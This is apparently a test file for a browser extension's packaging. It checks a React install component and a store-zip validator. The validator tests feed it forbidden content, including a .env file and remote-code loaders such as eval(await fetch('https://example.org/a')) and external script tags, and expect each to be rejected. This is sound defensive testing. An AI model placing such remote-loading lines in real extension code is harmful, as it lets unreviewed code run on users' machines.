import test from "node:test";
import assert from "node:assert/strict";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { readFileSync } from "node:fs";
import { STORE_URL } from "../src/lib/agent/oneClick.ts";
import { ExtensionInstall } from "../src/app/agent/ExtensionInstall.tsx";
import { checkStoreZip } from "../scripts/check-store.mjs";
import JSZip from "jszip";

test("install and update retain their steps until the listing is live",()=>{
  const page=readFileSync("src/app/agent/page.tsx","utf8");
  assert.equal(page.match(/<ExtensionInstall><ol/g)?.length,2);
  for(const steps of ["Load unpacked","Reload"]) {
    const link="https://chromewebstore.google.com/detail/example";
    const render=(url)=>renderToStaticMarkup(createElement(ExtensionInstall,{url},steps));
    assert.equal(render(""),steps);
    assert.equal(render(undefined),STORE_URL ? render(STORE_URL) : steps);
    assert.match(render(link),/>Add to Chrome</);
    assert.ok(render(link).includes(link) && !render(link).includes(steps));
  }
});

test("store archive rejects missing, private, executable and development extras",async()=>{
  const manifest=readFileSync("extension/manifest.json","utf8");
  const archive=new JSZip();
  archive.file("manifest.json",manifest);
  for(const name of ["panel","popup"]) archive.file(name+".html",readFileSync("extension/src/"+name+".html"));
  for(const name of ["panel","popup","content-board","content-site","background"]) archive.file(name+".js","void 0");
  for(const size of [16,48,128]) archive.file("icons/icon-"+size+".png",readFileSync("extension/icons/icon-"+size+".png"));
  const bytes=await archive.generateAsync({type:"nodebuffer"});
  await checkStoreZip(bytes,manifest);
  for(const file of [".env","tests/sample.ts","fixtures/a.html","popup.js.map","extra.js"]) {
    const zip=await JSZip.loadAsync(bytes);
    zip.file(file,"private");
    await assert.rejects(checkStoreZip(await zip.generateAsync({type:"nodebuffer"}),manifest));
  }
  for(const [name,body] of [["popup.js",null],["panel.js","import('https://example.org/a.js')"],
    ["background.js","eval(await fetch('https://example.org/a'))"],["content-site.js","document.createElement('script')"],
    ["popup.html",'<script src="https://example.org/a.js"></script>'],["manifest.json",'{"version":"0"}']]){
    const zip=await JSZip.loadAsync(bytes);
    if(body) zip.file(name,body); else zip.remove(name);
    await assert.rejects(checkStoreZip(await zip.generateAsync({type:"nodebuffer"}),manifest));
  }
});
